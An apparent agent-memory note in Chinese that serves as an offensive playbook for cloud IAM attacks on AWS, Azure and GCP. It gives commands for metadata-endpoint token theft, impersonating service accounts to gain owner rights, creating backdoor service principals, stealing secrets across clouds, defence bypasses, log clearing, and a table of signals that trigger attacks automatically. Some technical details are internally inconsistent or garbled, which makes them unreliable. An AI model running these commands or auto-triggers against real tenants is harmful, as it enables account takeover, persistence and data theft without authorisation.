---
name: ""
metadata: 
  node_type: memory
  originSessionId: 74682b14-a20a-4700-8e68-13dde76342ed
---

# 云IAM深度攻击全矩阵 v1.0
- **type**: project
- **related**: azure-ad-attack-skill, m365-entra-attack, cloud-metadata-ssrf-exploit, aksk-key-exploit, cloud-bucket-takeover, cicd-secrets-firebase-k8s
- **Why**: IAM是云的"内核"——Cloud PEASS研究显示21条AWS IAM提权路径、18条Azure RBAC提权路径、15条GCP IAM提权路径。ShinyHunters 2026年847天API密钥→97M条记录的教训：没有IAM深度审计=泄露。跨云攻击链需要统一理解三家的IAM原语差异。
- **How to apply**: 发现云资源→建立IAM基线(PMapper/AzurePEAS/GCPPEAS)→攻击路径分析(PMapper→BloodHound→Cartography)→按信号表触发提权。三云统一方法论：枚举权限→分析信任关系→利用委派/模拟/PassRole→横向移动→数据窃取。

---

## 1. AWS IAM 深度攻击

### 1.1 工具矩阵

| 工具 | 用途 | 安装/使用 |
|------|------|-----------|
| **PMapper (Principal Mapper)** | IAM权力度量+提权路径图分析 | `pip install pmapper` → `pmapper graph create` → `pmapper query "who can do iam:*"` |
| **CloudMapper** | AWS环境可视化+网络拓扑+IAM关系 | `pip install cloudmapper` → `cloudmapper collect` |
| **weirdAAL (AWS Attack Library)** | 服务枚举+权限滥用检测 | `python3 weirdAAL.py` |
| **Pacu** | AWS后利用框架 | `pip install pacu` → `run iam__privesc_scan` |
| **Cartography** | Neo4j资产关系图谱(28条AWS提权查询) | `pip install cartography` → 2025年PR#1831新增28条查询 |
| **enumerate-iam** | 有效权限枚举(低检测) | `python3 enumerate_iam.py --access-key --secret-key` |
| **Prowler** | 云安全审计 | `prowler aws --group iam` |
| **ScoutSuite** | 多云配置审计 | `scout aws` |
| **PacBot** | 策略合规自动化 | 组织级策略检查 |

### 1.2 最危险的IAM权限(2025 Redfox Security排名)

| 权限 | 利用方式 | 影响 |
|------|----------|------|
| `iam:CreatePolicyVersion` | 重写托管策略→`*:*` | 完全控制 |
| `iam:PassRole` + `lambda:CreateFunction` | 传admin角色给Lambda→执行窃取凭据 | 接管所有角色 |
| `iam:AttachUserPolicy` | 附加`AdministratorAccess`到用户 | 直接提权 |
| `iam:AttachRolePolicy` | 附加`AdministratorAccess`到角色 | 直接提权 |
| `sts:AssumeRole` (无条件) | 假设过度信任角色 | 横向移动 |
| `lambda:UpdateFunctionCode` | 注入恶意代码到生产Lambda | 供应链后门 |
| `iam:CreateAccessKey` | 给其他用户创建访问密钥 | 持久化 |
| `iam:AddUserToGroup` | 将用户添加到admin组 | 间接提权 |
| `ec2:RunInstances` + `iam:PassRole` | 启动带高权限角色的EC2 | 角色滥用 |
| `iam:SetDefaultPolicyVersion` | 切换策略版本到过宽松版本 | 策略绕过 |

### 1.3 PMapper 攻击路径分析

```bash
# 1. 收集数据
pmapper graph create --profile PROD

# 2. 交互式查询
pmapper query "who can do iam:*" --display
pmapper query "privesc access" --display
pmapper query "who can access *" --display

# 3. 导出图谱
pmapper graph display

# 4. 高级查询示例
pmapper query --principal AdminUser "can privesc"
pmapper query --principal s3-user "list resources"
```

**关键查询模式**:
```python
# 找到谁可以提权到admin
who can privesc to admin?

# 找到所有AssumeRole路径
show all sts:AssumeRole paths

# 找到从外部到内部的信任链
show inbound trust relationships
```

### 1.4 weirdAAL 服务枚举
```python
# 枚举S3
enumerate_s3_buckets()

# 枚举Lambda
enumerate_lambda()

# 枚举IAM
enumerate_iam_users_roles()

# 检查策略
check_policy_attachments()
```

### 1.5 Pacu iam__privesc_scan 模块
```text
Pacu> run iam__privesc_scan
  - 自动检测21种已知IAM提权路径
  - 输出提权可用路径+所需的最小权限
  - 支持增量扫描
```

### 1.6 Cartography 28条提权查询(2025新增)
GitHub PR#1831新增基于Rhino Security Labs研究的28条Neo4j查询:
```cypher
// 示例：找到有iam:CreatePolicyVersion权限的路径
MATCH (u:AWSUser)-[:CAN_CREATE_POLICY_VERSION]->(p:AWSPolicy)
WHERE p.arn CONTAINS "AdministratorAccess"
RETURN u.arn, p.arn

// 示例：找到PassRole→Lambda攻击链
MATCH (u:AWSUser)-[:CAN_PASS_ROLE]->(r:AWSRole)
MATCH (r)-[:CAN_ASSUME]->(a:AWSRole)
WHERE a.policy CONTAINS "AdministratorAccess"
RETURN u.arn, r.arn, a.arn
```

---

## 2. Azure IAM 深度攻击 (含跨租户)

### 2.1 工具矩阵

| 工具 | 用途 | 命令 |
|------|------|------|
| **AzurePEAS (CloudPEASS)** | Azure权限枚举+提权路径发现 | `.\AzurePEAS.ps1` |
| **MicroBurst** | Azure安全评估 | `Import-Module MicroBurst.psm1` |
| **ROADtools** | Entra ID枚举+令牌操纵 | `roadrecon gather` |
| **Stormspotter** | 图谱化攻击路径 | `stormspotter --secrets` |
| **AzureHound** | BloodHound数据导出 | `AzureHound -d` |
| **Prowler** | Azure安全审计 | `prowler azure --group iam` |

### 2.2 Managed Identity (托管标识) Abuse
**核心攻击链**: SSRF/RCE → IMDS端点 → 托管标识令牌 → 资源访问 → 身份链横移

```bash
# IMDS端点请求(需在Azure VM/App Service/Function内部)
# v1端点(不推荐，易用)
curl -H "Metadata: true" \
  "http://<IP>/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://example.com"

# v2端点(推荐，带session token)
# 1. 先获取session token
PUT "http://<IP>/metadata/identity/oauth2/token?api-version=2018-02-01"
Header: Metadata: true
X-Identity-Token: <session_token>
```

**身份链攻击路径**:
```
VM A(System MI, VM Contributor) → VM B(User MI, Key Vault Admin) → Key Vault(所有Secret)
```

**Storm-2949真实攻击链(2026年5月, Microsoft)**:
```
社工+SSPR → Entra ID账户沦陷
       ↓
Azure管理面操作(发布配置/Key Vault/RunCommand)
       ↓
RunCommand上执行IMDS请求 → 托管标识令牌窃取
       ↓
Key Vault → Storage → SQL → M365数据泄露
```

**检测三阶段(KQL)** :
```kusto
// Stage 1: VM执行事件
AzureActivity | where OperationName contains "RunCommand"
// Stage 2: IMDS查询活动
AADManagedIdentitySignInLogs | where UserAgent contains "Imds"
// Stage 3: Key Vault/资源异常访问
KeyVaultAuditLogs | where Operation == "Secret get"
```

### 2.3 跨租户攻击

**技术1: 多租户应用滥用**
```bash
# 发现多租户应用
roadrecon gather --multi-tenant
roadrecon gui

# 测试外部B2B用户提权
# 如果外部用户有 Directory.ReadWrite.All → 可添加自身为Global Admin
```

**技术2: 跨租户OAuth令牌重用**
```bash
# 将来自租户A的refresh_token对到租户B(如果应用配置允许多租户)
roadtx gettokens --target-tenant B --source-token token_from_A
```

**技术3: Azure AD B2B访客提权**
- 访客用户在目标租户的权限取决于配置
- 如果启用了External Identities自服务注册→可创建访客账户
- 访客账户+Application Administrator默认继承→到权限提升

### 2.4 OAuth应用权限滥用

**App Role vs Delegated Permission攻击**:
- **App Role(应用权限)**: 服务主体直接获得(无需用户登录)，后台运行
- **Delegated Permission(委托权限)**: 代表已登录用户

**高危App Role**:
| 权限 | 影响 |
|------|------|
| `Application.ReadWrite.All` | 创建/修改应用→后门 |
| `Directory.ReadWrite.All` | 全目录读写→用户密码重设 |
| `RoleManagement.ReadWrite.Directory` | 角色管理→提权到Global Admin |
| `AppRoleAssignment.ReadWrite.All` | 应用角色分配→为SP分配高权限 |
| `Policy.ReadWrite.ConditionalAccess` | 修改条件访问策略→禁用MFA |

**利用命令**:
```powershell
# 使用MicroBurst检查应用权限
Get-AzureAppRoleAssignment

# 利用AppRoleAssignment.ReadWrite.All提权
# 1. 创建新的服务主体
New-AzADServicePrincipal -DisplayName "BackdoorApp"
# 2. 为目标SP分配高权限app role
New-AzADAppRoleAssignment -ObjectId <sp-id> -PrincipalId <sp-id> -ResourceId <resource-sp-id> -AppRoleId <admin-role-id>
```

---

## 3. GCP IAM 深度攻击

### 3.1 工具矩阵

| 工具 | 用途 | 命令 |
|------|------|------|
| **GCPPEAS (CloudPEASS)** | GCP权限枚举+提权路径发现 | `.\GCPPEAS.ps1` |
| **CloudFox GCP** | 64模块全面枚举(Bishop Fox) | `cloudfox gcp` |
| **FoxMapper** | PMapper的GCP移植版(2026) | `foxmapper gcp` |
| **gcloud** | GCP原生CLI(不可或缺) | `gcloud auth login` |

### 3.2 Service Account模拟(GCP特权提升之王)

**核心**: 找到 `iam.serviceAccountTokenCreator` 权限 → 为任意SA生成access_token

```bash
# 1. 列举所有SA
gcloud iam service-accounts list --project <project-id>

# 2. 检查是否有TokenCreator权限
gcloud projects get-iam-policy <project-id> \
  --flatten="bindings[].members" \
  --format="table(bindings.role,bindings.members)" \
  | grep serviceAccountTokenCreator

# 3. 模拟高权限SA(关键提权)
gcloud auth print-access-token \
  --impersonate-service-account=[REDACTED-EMAIL]

# 4. 用模拟后的Token提权
gcloud projects add-iam-policy-binding <project-id> \
  --member="user:[REDACTED-EMAIL]" \
  --role="roles/owner" \
  --impersonate-service-account=[REDACTED-EMAIL]
```

**Token Creator是最危险的GCP角色**: 控制模拟路径=控制整个环境。

### 3.3 隐式委派 (Implicit Delegation)
当SA_A有`iam.serviceAccounts.actAs`权限允许SA_B模拟SA_A时，SA_B可以自动继承SA_A的所有权限。

```bash
# 检查哪些SA可以模拟哪些SA
gcloud iam service-accounts get-iam-policy <sa>@<project>.example.com
```

**隐式委派链**:
```
SA_1(storage.admin) → actAs → SA_2(compute.admin) → actAs → SA_3(owner)
```
攻击者控制SA_1即可通过委派链获得Owner。

### 3.4 域范围委托 (Domain-Wide Delegation, DWD)
**最危险的GCP→Workspace桥接技术**:

DWD允许一个GCP SA模拟Google Workspace用户在整个域中的数据。

```bash
# 1. 找到启用了DWD的SA
# 需要在Google Admin Console中查看(API控件→域范围委托)

# 2. 使用DWD模拟任意Workspace用户(包括Super Admin)
# 使用DeleFriend/DelePwn工具
python3 delefriend.py --target-domain example.com

# 3. 模拟后可以:
# - 读取所有用户邮件(Gmail API)
# - 读取所有Drive文件(Drive API)
# - 创建/修改用户(Admin SDK Directory API)
# - 创建管理员账户→完全控制Workspace
```

**DeleFriend/DelePwn攻击流程**:
```
枚举GCP项目 → 找到带serviceAccountKeys.create的SA
         ↓
生成JWT令牌(带OAuth scope: https://example.com/auth/admin.directory.user)
         ↓
创建SA Key → 使用DWD模拟域管理员
         ↓
创建新的Workspace管理员账户 → 完全控制
```

**外部SA后门(2025年最被低估的威胁)**:
```json
// 攻击者控制的GCP项目的SA被添加到你项目的IAM中
{
  "role": "roles/storage.admin",
  "members": [
    "serviceAccount:[REDACTED-EMAIL]"
  ]
}
```
- 无需MFA、无需密码轮转、永久桥接
- 如果外部SA也拥有 `iam.serviceAccountTokenCreator` → 可横向移动到内部SA

### 3.5 SSRF → 元数据端点 → SA模拟

```bash
# GCP元数据端点(不需要Header)
curl -s -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"

# 查看OAuth scope(关键——决定令牌能力)
curl -s -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes"
```

**OAuth Scopes vs IAM Roles**:
- 宽IAM角色 + 窄Scope = 近乎无用的令牌
- 窄IAM角色 + `cloud-platform` Scope = 令牌可用于所有API
- **必须两者都检查**

### 3.6 "Tag Your Way In" 提权 (Mitiga, Ariel Kalman)

GCP IAM Condition使用标签做访问控制时的新攻击面:
```
1. 攻击者有 roles/resourcemanager.tagUser + roles/viewer
2. 枚举IAM策略→发现某些角色通过标签条件控制
3. 创建/绑定所需标签→满足条件→获得提升的角色
```

**检测**: Cloud Audit Logs中的`CreateTagBinding`来自非标签管理者的用户

---

## 4. IAM提权路径Top10(跨云统一)

| 排名 | 路径 | 云 | 关键权限 | 利用工具 |
|------|------|-----|----------|----------|
| 1 | PassRole→EC2/Lambda | AWS | `iam:PassRole` + `ec2:RunInstances` | Pacu |
| 2 | Token Creator→Impersonation | GCP | `iam.serviceAccountTokenCreator` | gcloud/CloudFox |
| 3 | IMDS→ManagedIdentity | Azure | SSRF→IMDS→令牌 | ROADtools/MicroBurst |
| 4 | CreatePolicyVersion→Admin | AWS | `iam:CreatePolicyVersion` | PMapper/Pacu |
| 5 | AppRoleAssignment→GlobalAdmin | Azure | `AppRoleAssignment.ReadWrite.All` | MicroBurst |
| 6 | Domain-Wide Delegation | GCP | `serviceAccountKeys.create` + DWD | DeleFriend |
| 7 | Application Administrator→SP | Azure | `Application Administrator` | ROADtools |
| 8 | AssumeRole→CrossAccount | AWS | `sts:AssumeRole`(无条件) | Pacu/enumerate-iam |
| 9 | TagCondition→Role Escape | GCP | `roles/resourcemanager.tagUser` | 手动 |
| 10 | External SA→Backdoor | GCP/AWS | 跨项目SA绑定 | CloudFox/PMapper |

---

## 5. 工具矩阵深度对比

| 工具 | AWS | Azure | GCP | 核心价值 |
|------|-----|-------|-----|----------|
| **PMapper** | ★★★★★ | - | - | IAM权力度量+提权路径图 |
| **CloudMapper** | ★★★★ | - | - | 可视化网络+IAM拓扑 |
| **weirdAAL** | ★★★★ | - | - | 服务枚举+权限测试 |
| **Pacu** | ★★★★★ | - | - | 全自动IAM提权扫描 |
| **Cartography** | ★★★★ | ★★★ | ★★★ | Neo4j跨云资产图谱 |
| **CloudPEASS** | ★★★★ | ★★★★ | ★★★★ | 三云权限枚举+提权检测 |
| **Prowler** | ★★★★★ | ★★★★ | ★★★★ | 全面安全审计 |
| **ScoutSuite** | ★★★★ | ★★★★ | ★★★★ | 配置缺陷发现 |
| **Komiser** | ★★★ | ★★★ | ★★★ | 成本+安全可视化 |
| **PacBot** | ★★★★ | - | - | 策略自动化+合规 |
| **CloudFox** | ★★★ | - | ★★★★★ | GCP枚举专家 |
| **FoxMapper** | ★★★★★ | - | ★★★★ | PMapper扩展到GCP(2026) |
| **ROADtools** | - | ★★★★★ | - | Entra ID枚举+令牌操纵 |
| **AzureHound** | - | ★★★★★ | - | BloodHound Azure数据 |
| **Stormspotter** | - | ★★★★ | - | 图谱化攻击路径 |
| **Stratus Red Team** | ★★★★ | ★★★★ | ★★★★ | MITRE ATT&CK模拟 |

---

## 6. 跨云横向移动

### 6.1 AWS→Azure
```bash
# 1. 窃取AWS Secrets Manager中的Azure凭据
aws secretsmanager list-secrets
aws secretsmanager get-secret-value --secret-id Azure/ServicePrincipal

# 2. 使用SP Secret认证到Azure
Connect-AzAccount -ServicePrincipal -TenantId <tid> -ApplicationId <appid>
```

### 6.2 Azure→GCP
```bash
# 1. Azure Key Vault中寻找GCP SA Key
az keyvault secret list --vault-name <kv>
az keyvault secret show --vault-name <kv> --name gcp-sa-key

# 2. 使用GCP SA Key认证
gcloud auth activate-service-account --key-file=sa-key.json
```

### 6.3 GCP→AWS
```bash
# 1. GCP Secret Manager中窃取AWS AK/SK
gcloud secrets list
gcloud secrets versions access latest --secret=aws-credentials

# 2. 配置AWS CLI
aws configure set aws_access_key_id <AK>
aws configure set aws_secret_access_key <SK>
```

### 6.4 Workload Identity Federation 滥用
三方云都支持Workload Identity Federation(外部身份联合)：
- AWS → GCP: GCP Workload Identity Pool配置为信任AWS IAM角色
- Azure → AWS: AWS IAM OIDC Provider配置为信任Azure Managed Identity
- GCP → Azure: Azure AD配置为信任GCP Service Account

```bash
# AWS OIDC → Azure 交叉认证
# 配置AWS IAM OIDC Provider指向Azure AD租户
# 利用STS AssumeRoleWithWebIdentity获取AWS临时凭据
aws sts assume-role-with-web-identity \
  --role-arn arn:aws:iam::<account>:role/<role> \
  --role-session-name cross-cloud \
  --web-identity-token <azure_ad_token>
```

---

## 7. 云SSRF→元数据端点→IAM凭证窃取

| 云 | 元数据端点 | 特殊Header | 获取凭据 |
|----|-----------|-----------|----------|
| AWS | `http://<IP>/latest/meta-data/iam/security-credentials/<role>` | 无(IMDSv1)；PUT token(IMDSv2) | EC2/ECS/Lambda |
| Azure | `http://<IP>/metadata/identity/oauth2/token` | `Metadata: true` | VM/App Service/Function |
| GCP | `http://metadata.google.internal/computeMetadata/v1/...` | `Metadata-Flavor: Google` | Compute Engine/Cloud Run/GAE |
| 阿里云 | `http://<IP>/latest/meta-data/ram/security-credentials/<role>` | 无 | ECS/FC |
| 华为云 | `http://<IP>/openstack/latest/securitykey` | 无 | ECS |
| 腾讯云 | `http://example.com/latest/meta-data/cam/security-credentials/<role>` | 无 | CVM |

**IMDSv2绕过(当启用PUT token要求时)**:
- 检查是否所有资源都强制IMDSv2(许多只在部分启用)
- 利用AWS Lambda/ECS/Fargate——它们默认使用IMDSv1
- SSRF时尝试直接访问v1端点——如果未完全关闭则直接绕过

---

## 8. 自动触发信号表

| 信号 | 检测位置 | 触发动作 | 优先级 |
|------|----------|----------|--------|
| 发现AWS云环境(example.com) | Burp/Yakit | PMapper graph create+iam__privesc_scan | P0 |
| 发现Azure云环境(example.com) | Burp/Yakit | ROADtools gather+AzureHound+MicroBurst | P0 |
| 发现GCP云环境(example.com) | Burp/Yakit | CloudFox GCP 64模块全枚举 | P0 |
| 发现STS API调用(example.com) | Burp MITM | PMapper查询AssumeRole路径 | P1 |
| 发现IAM API调用(example.com) | Burp MITM | 提取参数→枚举权限+检查PassRole链 | P0 |
| 发现SSRF参数(URL/file/proxy) | Burp MITM | 测试IMDSv1/v2端点+七云元数据端点 | P0 |
| 发现169.254.169.254 | Chrome/Burp | 云元数据SSRF测试+令牌窃取验证 | P0 |
| 发现Key Vault域名(.example.com) | Burp/Yakit | Managed Identity令牌→KV Secret读取 | P0 |
| 发现AWS Key ID(AKIA开头) | Chrome/Yakit | 验证Key有效性+enumerate-iam权限枚举 | P0 |
| 发现Service Account Key(JSON) | Chrome/Yakit | gcloud激活→CloudFox枚举+检查DWD配置 | P0 |
| 发现Azure SP Secret | Chrome/Yakit | Connect-AzAccount→ROADtools+AzureHound | P0 |
| 发现GCP项目ID | Chrome/Yakit | gcloud配置→CloudFox全模块枚举 | P1 |
| 发现OIDC/OAuth配置 | Burp/Yakit | 检查Workload Identity Federation滥用 | P1 |
| 发现Bucket/Storage URL | Burp/Yakit | 检查bucket策略→公共访问→IAM用户泄露 | P1 |
| 发现AWS Lambda/Step Functions | Burp/Yakit | 检查Lambda策略→UpdateFunctionCode滥用 | P1 |
| 发现CF API端点(.example.com) | Burp/Yakit | CloudFront→Lambda@Edge→IAM角色链 | P2 |
| 发现Service Principal注入 | Burp MITM | 检查AppRoleAssignment→Global Admin提权 | P0 |
| 发现K8s Service Account Token | Chrome/Yakit | GKE→GCP SA→IAM桥接 | P1 |
| 发现Terraform State文件 | Chrome/Yakit | 解析state→AK/SK+SA Key提取 | P0 |
| 发现Federation端点(ADFS/Okta) | Burp/Yakit | SAML/WS-Fed→令牌伪造→跨云认证 | P1 |

---

## 9. IAM防御深度要点(攻击绕过的角度)

| 防御 | 攻击绕过 |
|------|----------|
| AWS IMDSv2强制 | 利用未强制v2的服务(Lambda/ECS v1默认) |
| Azure Token Protection | 设备绑定令牌在本地拷贝后仍可重用 |
| GCP OAuth Scopes限制 | 找到带cloud-platform scope的实例 |
| SCP(Service Control Policy) | 检查是否存在未被SCP覆盖的region/service |
| AWS IAM Conditions(MFA/IP) | 找到未配置Conditions的策略 |
| Azure Conditional Access | 使用Device Code流绕过设备策略 |
| GCP Organization Policy | 找到未继承组织策略的Project |
| 密钥轮转策略 | 使用轮转前的旧Key(仍有效) |
| PIM(Just-In-Time) | 在PIM激活窗口期间攻击 |
| 跨云联合信任 | 利用OIDC Provider信任配置遗漏 |

---

## 10. ShinyHunters "Operation SOLARGRAFT" 复盘(2026 Q1)

**攻击链(T+时间线)**:
```
T+0h    : GitHub Actions泄露847天前未轮转的CI/CD Key(初始访问)
T+8s    : ListRoles → ListUsers(Pacu风格爆发式枚举)
T+31s   : AssumeRole → OrganizationAccountAccessRole(无MFA条件)
T+8h    : CreateUser + AttachPolicy(持久化admin后门)
Day 1   : EBS快照→设为公开(默认KMS密钥)
6.5h    : s3 sync → ap-southeast-1(340GB) → 97M条记录
```

**教训**:
- 未设置 `aws:MultiFactorAuthPresent` → 关键API操作无MFA
- 无SCP阻止 `iam:CreateAccessKey` → 可创建持久化密钥
- 847天未轮转CI/CD Key → 泄露即完全控制
- **总损失: 3.4亿欧元+**

---

## 11. L1-L4 深度递进路径

### L1 (基础枚举)
```
Cloud令牌发现→PMapper/CloudFox/ROADtools基础枚举→Prowler/ScoutSuite配置审计→Cartography图谱构建
```

### L2 (攻击路径分析)
```
PMapper提权路径查询→AzureHound→BloodHound→Stormspotter→CloudPEASS提权检测→enumerate-iam有效权限确认
```

### L3 (权限提升)
```
PassRole→EC2/Lambda → IMDS令牌窃取→Token Creator模拟SA→CreatePolicyVersion→AssumeRole→跨账户→AppRoleAssignment提权→DWD
```

### L4 (完全控制+跨云)
```
Workload Identity Federation滥用→跨云AK/SK窃取→Secret Manager提权→所有云完全控制→日志清理+数据窃取
```

---

## 12. 关联知识库

| 关联Skill | 说明 |
|-----------|------|
| azure-ad-attack-skill | Azure AD/Entra ID专门攻击矩阵 |
| cloud-metadata-ssrf-exploit | 元数据端点SSRF——七云覆盖 |
| aksk-key-exploit | AK/SK密钥泄露利用链 |
| cloud-bucket-takeover | 云存储Bucket枚举接管 |
| cicd-secrets-firebase-k8s | CI/CD管道+Firebase+K8s密钥 |
| cloud-aksk-credential-leak | 云AKSK泄露源全景+工具链 |
